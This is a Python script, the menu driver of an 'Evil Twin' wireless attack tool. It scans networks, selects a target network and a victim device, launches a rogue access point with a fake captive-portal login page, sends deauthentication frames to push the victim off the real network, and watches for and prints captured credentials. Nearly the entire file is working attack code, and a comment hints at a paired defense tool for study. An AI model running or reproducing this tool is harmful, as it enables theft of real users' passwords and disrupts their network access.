#!/usr/bin/env python3
"""
TOOL 1: Evil Twin attack tool. One menu, full chain: scan -> pick target ->
find a victim -> stand up the rogue AP -> deauth the victim -> capture creds.

Run as root: sudo python3 attack_tool.py
"""

import os
import re
import shutil
import subprocess
import sys
import threading

from common import config
from common.interfaces import require_root, set_monitor, set_managed
from attack.scanner import scan_networks, print_networks, find_clients, print_clients
from attack.rogue_ap import RogueAP
from attack.deauth import deauth
from attack.portal.app import PortalServer

# shared across menu actions
STATE = {
    "mon_iface": config.MON_IFACE,
    "ap_iface": config.AP_IFACE,
    "networks": [],
    "target": None,
    "clients": [],
    "victim": None,
    "rogue_ap": RogueAP(),
    "portal": None,
    "twin_watch_stop": None,
    "cred_watch_thread": None,
    "conn_watch_thread": None,
}


def list_wireless_ifaces():
    """Return interface names parsed out of `iw dev` output."""
    try:
        out = subprocess.run(["iw", "dev"], capture_output=True, text=True, check=True).stdout
        return re.findall(r"Interface\s+(\S+)", out)
    except Exception:
        return []


def check_prereqs():
    """Root and hostapd both have to be available before anything else works."""
    require_root()
    if shutil.which("hostapd") is None:
        print("[!] hostapd not found. Run: sudo apt install hostapd (see README.md's Setup section)")
        raise SystemExit(1)


def choose_adapters():
    """Show detected adapters and let the user override the config defaults."""
    found = list_wireless_ifaces()
    print("\nDetected wireless interfaces:", found if found else "(none detected)")
    print(f"Default MON_IFACE (scan/deauth): {STATE['mon_iface']}")
    print(f"Default AP_IFACE  (rogue AP)   : {STATE['ap_iface']}")
    choice = input("Press Enter to accept defaults, or type 'change' to override: ").strip()
    if choice.lower() == "change":
        mon = input(f"MON_IFACE [{STATE['mon_iface']}]: ").strip()
        ap = input(f"AP_IFACE [{STATE['ap_iface']}]: ").strip()
        if mon:
            STATE["mon_iface"] = mon
        if ap:
            STATE["ap_iface"] = ap


def ensure_monitor_mode():
    """Re-check monitor mode every time rather than trusting a flag - the defense tool can be sharing this card."""
    set_monitor(STATE["mon_iface"])


# ---------------------------------------------------------------------------
# Menu actions
# ---------------------------------------------------------------------------

def action_scan():
    """Menu option 1: scan and store the results in STATE for the next steps."""
    ensure_monitor_mode()
    STATE["networks"] = scan_networks(STATE["mon_iface"])
    print_networks(STATE["networks"])


def action_select_target():
    """Menu option 2: let the user pick one of the scanned networks as the target."""
    if not STATE["networks"]:
        print("[!] Run option 1 (scan) first.")
        return
    print_networks(STATE["networks"])
    idx = input("Select target # : ").strip()
    if not idx.isdigit() or not (1 <= int(idx) <= len(STATE["networks"])):
        print("[!] Invalid selection.")
        return
    STATE["target"] = STATE["networks"][int(idx) - 1]
    print(f"[+] Target set: {STATE['target']['ssid']} ({STATE['target']['bssid']})")


def action_identify_victim():
    """Menu option 3: listen for the target's clients and let the user pick a victim."""
    target = STATE["target"]
    if not target:
        print("[!] Select a target first (option 2).")
        return
    ensure_monitor_mode()
    print(f"[*] Target network: '{target['ssid']}' ({target['bssid']})")
    duration = input("Listen duration in seconds [30]: ").strip()
    duration = int(duration) if duration.isdigit() else 30
    STATE["clients"] = find_clients(STATE["mon_iface"], target["bssid"], target["channel"], duration)
    if not STATE["clients"]:
        print("[!] No clients seen. Try again or increase duration.")
        return
    print_clients(STATE["clients"])
    idx = input("Select victim # : ").strip()
    if not idx.isdigit() or not (1 <= int(idx) <= len(STATE["clients"])):
        print("[!] Invalid selection.")
        return
    chosen = STATE["clients"][int(idx) - 1]
    STATE["victim"] = chosen["mac"]
    print(f"[+] Victim set: {STATE['victim']} on '{target['ssid']}' ({target['bssid']})")


def _watch_credentials_background(stop_event):
    """Polls CREDS_FILE for new lines so a capture gets announced right away."""
    seen = 0
    if os.path.exists(config.CREDS_FILE):
        with open(config.CREDS_FILE) as f:
            seen = len(f.readlines())
    while not stop_event.is_set():
        if os.path.exists(config.CREDS_FILE):
            with open(config.CREDS_FILE) as f:
                lines = f.readlines()
            if len(lines) > seen:
                for line in lines[seen:]:
                    print(f"\n>>> CREDENTIALS CAPTURED <<<\n    {line.strip()}\n")
                seen = len(lines)
                print(PROMPT, end="", flush=True)  # reprint prompt scrolled past by the lines above
        stop_event.wait(1)


def _watch_connections_background(stop_event):
    """
    Tails dnsmasq's lease file and announces the first time each device gets
    an IP from the rogue AP. dnsmasq rewrites the whole file each time
    instead of appending, so we just re-read it and diff against MACs
    already announced.
    """
    announced = set()
    while not stop_event.is_set():
        if os.path.exists(config.DHCP_LEASE_FILE):
            with open(config.DHCP_LEASE_FILE) as f:
                for line in f:
                    fields = line.split()
                    if len(fields) < 4:
                        continue
                    mac, ip, hostname = fields[1], fields[2], fields[3]
                    if mac in announced:
                        continue
                    announced.add(mac)
                    name = hostname if hostname != "*" else "(unknown)"
                    tag = " <-- this is your selected victim" if mac == STATE["victim"] else ""
                    print(f"\n>>> DEVICE CONNECTED TO EVIL TWIN <<<\n"
                          f"    MAC: {mac}  IP: {ip}  Name: {name}{tag}\n")
                    print(PROMPT, end="", flush=True)
        stop_event.wait(1)


def action_start_twin():
    """
    Menu option 4: bring up the rogue AP, then the portal, then the watcher
    threads - in that order, since each stage needs the previous one running.
    """
    target = STATE["target"]
    if not target:
        print("[!] Select a target first (option 2).")
        return
    if STATE["portal"] is not None:
        print("[!] Evil Twin already running. Run option 7 (cleanup) before starting another.")
        return
    print("[*] Stage: bringing up the rogue AP (hostapd + dnsmasq)...")
    ok = STATE["rogue_ap"].start(target["ssid"], target["channel"], STATE["ap_iface"])
    if not ok:
        print("[!] Rogue AP failed to start - see messages above.")
        return
    print("[*] Stage: starting captive portal on port 80...")
    STATE["portal"] = PortalServer(target["ssid"])
    STATE["portal"].start()
    STATE["twin_watch_stop"] = threading.Event()
    STATE["cred_watch_thread"] = threading.Thread(
        target=_watch_credentials_background, args=(STATE["twin_watch_stop"],), daemon=True
    )
    STATE["conn_watch_thread"] = threading.Thread(
        target=_watch_connections_background, args=(STATE["twin_watch_stop"],), daemon=True
    )
    STATE["cred_watch_thread"].start()
    STATE["conn_watch_thread"].start()
    print("[+] Evil Twin is live. Victims joining will be redirected to the login page.")


def action_deauth_victim():
    """Menu option 5: deauth the selected victim from the target AP."""
    target = STATE["target"]
    victim = STATE["victim"]
    if not target or not victim:
        print("[!] Need both a target (option 2) and a victim (option 3).")
        return
    print(f"[*] Target: '{target['ssid']}' ({target['bssid']})  Victim: {victim}")
    ensure_monitor_mode()
    deauth(STATE["mon_iface"], target["bssid"], victim, target["channel"])


def action_show_credentials():
    """Dumps everything captured so far - live captures already print via the background watcher."""
    if not os.path.exists(config.CREDS_FILE):
        print(f"[!] {config.CREDS_FILE} does not exist yet - no credentials captured.")
        return
    with open(config.CREDS_FILE) as f:
        lines = f.readlines()
    if not lines:
        print("[!] No credentials captured yet.")
        return
    print(f"[*] {len(lines)} credential(s) captured so far:")
    for line in lines:
        print("    " + line.strip())


def action_cleanup():
    """
    Menu option 7: stop the watcher threads before tearing down the
    portal/AP they're watching, then restore the interface.
    """
    print("[*] Cleaning up...")
    if STATE["twin_watch_stop"] is not None:
        STATE["twin_watch_stop"].set()
        STATE["cred_watch_thread"].join(timeout=2)
        STATE["conn_watch_thread"].join(timeout=2)
        STATE["cred_watch_thread"] = None
        STATE["conn_watch_thread"] = None
        STATE["twin_watch_stop"] = None
    if STATE["portal"] is not None:
        STATE["portal"].stop()
        STATE["portal"] = None
    STATE["rogue_ap"].stop(STATE["ap_iface"])
    set_managed(STATE["mon_iface"])
    print("[+] Cleanup done. Both adapters restored to managed mode.")


MENU = """
=== Evil Twin Attack Tool ===
1) Scan networks (60s)
2) Select target
3) Identify victim (clients)
4) Start Evil Twin (AP + DNS + portal)
5) Deauth victim
6) Show captured credentials
7) Cleanup & restore
0) Exit
"""

PROMPT = "Choose an option: "

ACTIONS = {
    "1": action_scan,
    "2": action_select_target,
    "3": action_identify_victim,
    "4": action_start_twin,
    "5": action_deauth_victim,
    "6": action_show_credentials,
    "7": action_cleanup,
}


def main():
    """Entry point: check prerequisites, then loop the menu until the user exits."""
    check_prereqs()
    choose_adapters()
    while True:
        print(MENU)
        choice = input(PROMPT).strip()
        if choice == "0":
            print("[*] Exiting. Running cleanup first...")
            action_cleanup()
            break
        action = ACTIONS.get(choice)
        if action is None:
            print("[!] Invalid option.")
            continue
        try:
            action()
        except Exception as e:
            print(f"[!] Error: {e}")


if __name__ == "__main__":
    main()
